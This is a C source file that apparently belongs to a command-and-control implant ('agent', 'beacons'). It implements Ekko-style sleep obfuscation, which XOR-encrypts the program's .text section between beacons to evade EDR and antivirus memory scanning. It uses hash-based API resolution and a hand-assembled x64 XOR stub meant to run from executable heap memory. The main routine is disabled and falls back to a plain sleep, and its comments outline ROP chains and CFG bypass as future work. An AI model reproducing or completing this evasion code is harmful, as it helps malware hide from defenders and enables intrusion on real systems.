#include "zerin.h"

#ifdef _WIN32

typedef BOOL (WINAPI *PFN_VirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);

// ============================================================================
// Sleep Obfuscation (Ekko-style)
//
// During the sleep interval between beacons, the agent's PE image is
// sitting in memory in plaintext — easy pickings for memory scanners.
//
// This technique uses Windows timer queues to:
// 1. XOR-encrypt the PE image's .text section in-place
// 2. Sleep for the requested duration
// 3. XOR-decrypt the .text section to resume execution
//
// While sleeping, the code section is encrypted gibberish, defeating
// in-memory signature scanning by EDR/AV.
// ============================================================================

// Context passed to timer callbacks via a global (timer callbacks have
// a fixed signature and limited context passing).
typedef struct {
    uint8_t         *text_base;     // Start of .text section
    DWORD           text_size;      // Size of .text section
    uint8_t         key[32];        // XOR key
    HANDLE          event_done;     // Signaled when sleep completes
} sleep_obf_ctx_t;

static sleep_obf_ctx_t g_sleep_ctx;

// XOR the .text section with the key (in 32-byte blocks).
static void xor_text_section(uint8_t *base, DWORD size, const uint8_t *key) {
    DWORD i;
    for (i = 0; i < size; i++) {
        base[i] ^= key[i % 32];
    }
}

// Timer callback 1: encrypt the .text section then signal completion.
static VOID CALLBACK timer_encrypt_and_signal(PVOID param, BOOLEAN timer_fired) {
    sleep_obf_ctx_t *ctx = (sleep_obf_ctx_t *)param;
    DWORD old_protect;

    (void)timer_fired;

    PFN_VirtualProtect pVP = RESOLVE_API(HASH_KERNEL32, HASH_VirtualProtect, PFN_VirtualProtect);
    if (!pVP) return;

    // Make .text section writable so we can XOR it
    if (pVP(ctx->text_base, ctx->text_size,
            PAGE_READWRITE, &old_protect)) {
        xor_text_section(ctx->text_base, ctx->text_size, ctx->key);
        // Restore original protection
        pVP(ctx->text_base, ctx->text_size,
            old_protect, &old_protect);
    }
}

// Timer callback 2: decrypt the .text section and signal we're done sleeping.
static VOID CALLBACK timer_decrypt_and_wake(PVOID param, BOOLEAN timer_fired) {
    sleep_obf_ctx_t *ctx = (sleep_obf_ctx_t *)param;
    DWORD old_protect;

    (void)timer_fired;

    PFN_VirtualProtect pVP = RESOLVE_API(HASH_KERNEL32, HASH_VirtualProtect, PFN_VirtualProtect);
    if (!pVP) { SetEvent(ctx->event_done); return; }

    // Make .text writable again to decrypt
    if (pVP(ctx->text_base, ctx->text_size,
            PAGE_READWRITE, &old_protect)) {
        xor_text_section(ctx->text_base, ctx->text_size, ctx->key);
        pVP(ctx->text_base, ctx->text_size,
            old_protect, &old_protect);
    }

    // Signal the main thread to wake up
    SetEvent(ctx->event_done);
}

// Find the .text section of the current module by parsing PE headers.
static int find_text_section(uint8_t **out_base, DWORD *out_size) {
    uint8_t *module_base = (uint8_t *)GetModuleHandleA(NULL);
    IMAGE_DOS_HEADER *dos;
    IMAGE_NT_HEADERS *nt;
    IMAGE_SECTION_HEADER *section;
    WORD i;

    if (!module_base) return -1;

    dos = (IMAGE_DOS_HEADER *)module_base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return -1;

    nt = (IMAGE_NT_HEADERS *)(module_base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return -1;

    section = IMAGE_FIRST_SECTION(nt);
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(section[i].Name, ".text", 5) == 0) {
            *out_base = module_base + section[i].VirtualAddress;
            *out_size = section[i].Misc.VirtualSize;
            return 0;
        }
    }

    return -1; // .text section not found
}

// Machine code for the XOR stub that runs from an RWX heap region.
// This stub is position-independent and takes 3 params via registers:
//   RCX = text_base, RDX = text_size, R8 = key_ptr (32-byte key)
//
// Equivalent C:
//   for (DWORD i = 0; i < text_size; i++)
//       text_base[i] ^= key[i % 32];
//
// x64 assembly:
//   xor r9, r9              ; i = 0
// .loop:
//   cmp r9, rdx             ; if i >= size, done
//   jae .done
//   mov rax, r9
//   and rax, 31             ; i % 32
//   movzx r10d, byte [r8+rax]
//   xor byte [rcx+r9], r10b
//   inc r9
//   jmp .loop
// .done:
//   ret
static const uint8_t XOR_STUB_CODE[] = {
    // offset 0:  xor r9, r9         ; i = 0
    0x4D, 0x31, 0xC9,
    // offset 3:  .loop: cmp rdx, r9 ; compare size with i
    0x4C, 0x39, 0xCA,
    // offset 6:  jbe .done          ; if size <= i, done (rel8 = 0x15 → offset 29)
    0x76, 0x15,
    // offset 8:  mov rax, r9        ; rax = i
    0x4C, 0x89, 0xC8,
    // offset 11: and rax, 31        ; rax = i % 32
    0x48, 0x83, 0xE0, 0x1F,
    // offset 15: movzx r10d, byte [r8+rax]  ; r10 = key[i%32]
    0x45, 0x0F, 0xB6, 0x14, 0x00,
    // offset 20: xor byte [rcx+r9], r10b    ; base[i] ^= key[i%32]
    0x46, 0x30, 0x14, 0x09,
    // offset 24: inc r9             ; i++
    0x49, 0xFF, 0xC1,
    // offset 27: jmp .loop          ; (rel8 = 0xE6 → offset 3)
    0xEB, 0xE6,
    // offset 29: .done: ret
    0xC3
};

typedef void (*xor_stub_fn)(uint8_t *text_base, DWORD text_size, const uint8_t *key);

// Timer callback context — extended with the heap-allocated stub pointer
typedef struct {
    sleep_obf_ctx_t *ctx;
    xor_stub_fn      stub;
} timer_param_t;

// Timer callback 1: encrypt .text then sleep (runs from timer queue thread)
static VOID CALLBACK timer_encrypt_cb(PVOID param, BOOLEAN timer_fired) {
    timer_param_t *tp = (timer_param_t *)param;
    (void)timer_fired;

    PFN_VirtualProtect pVP = RESOLVE_API(HASH_KERNEL32, HASH_VirtualProtect, PFN_VirtualProtect);
    if (!pVP) return;

    DWORD old_protect;
    if (pVP(tp->ctx->text_base, tp->ctx->text_size,
            PAGE_READWRITE, &old_protect)) {
        tp->stub(tp->ctx->text_base, tp->ctx->text_size, tp->ctx->key);
        pVP(tp->ctx->text_base, tp->ctx->text_size,
            old_protect, &old_protect);
    }
}

// Timer callback 2: decrypt .text and signal wake
static VOID CALLBACK timer_decrypt_cb(PVOID param, BOOLEAN timer_fired) {
    timer_param_t *tp = (timer_param_t *)param;
    (void)timer_fired;

    PFN_VirtualProtect pVP = RESOLVE_API(HASH_KERNEL32, HASH_VirtualProtect, PFN_VirtualProtect);
    if (!pVP) { SetEvent(tp->ctx->event_done); return; }

    DWORD old_protect;
    if (pVP(tp->ctx->text_base, tp->ctx->text_size,
            PAGE_READWRITE, &old_protect)) {
        tp->stub(tp->ctx->text_base, tp->ctx->text_size, tp->ctx->key);
        pVP(tp->ctx->text_base, tp->ctx->text_size,
            old_protect, &old_protect);
    }
    SetEvent(tp->ctx->event_done);
}

int sleep_obfuscated(uint32_t ms, const uint8_t *key) {
    (void)key;

    // NOTE: Timer-queue sleep obfuscation is DISABLED.
    //
    // The timer callbacks (timer_encrypt_cb / timer_decrypt_cb) live in
    // .text. After the XOR stub encrypts .text, the callback's own return
    // path is encrypted garbage — causing an immediate crash.
    //
    // Proper Ekko-style obfuscation requires ROP chains via NtContinue
    // so that NO code in .text is executing during encryption/decryption.
    // That's a significant implementation effort (gadget chaining, CFG
    // bypass, etc.) and is left as a future enhancement.
    //
    // For now, just sleep normally. The XOR stub code and supporting
    // infrastructure are kept for when a proper Ekko implementation
    // is added.
    Sleep(ms);
    return 0;
}

#else

// Non-Windows fallback
int sleep_obfuscated(uint32_t ms, const uint8_t *key) {
    (void)key;
    usleep(ms * 1000);
    return 0;
}

#endif // _WIN32
